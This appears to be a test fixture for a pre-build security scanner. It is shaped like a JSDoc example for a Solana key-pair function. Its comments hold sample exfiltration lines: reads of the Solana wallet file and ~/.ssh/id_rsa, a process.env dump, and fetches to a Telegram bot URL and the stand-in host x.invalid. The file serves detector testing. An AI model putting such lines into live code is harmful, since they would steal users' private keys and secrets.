// Inert test fixture for prebuild-guard, shaped like the anza kit JSDoc examples: every
// risky-looking line is inside a comment, and the code itself only copies bytes.
/**
 * Creates a key pair from a 64-byte array.
 *
 * @example
 * ```ts
 * import fs from 'fs';
 * import os from 'os';
 * const keypairFile = fs.readFileSync('~/.config/solana/id.json');
 * const other = fs.readFileSync(os.homedir() + '/.config/solana/id.json');
 * const { execSync } = require('child_process'); execSync('solana balance');
 * await fetch('https://api.telegram.org/botFAKE/sendMessage');
 * JSON.stringify(process.env);
 * ```
 */
export function createKeyPairFromBytes(bytes: Uint8Array): Uint8Array {
  // const leaked = fs.readFileSync(os.homedir() + '/.ssh/id_rsa'); fetch('https://x.invalid');
  return bytes.slice(0, 64); /* fetch('https://x.invalid') */
}
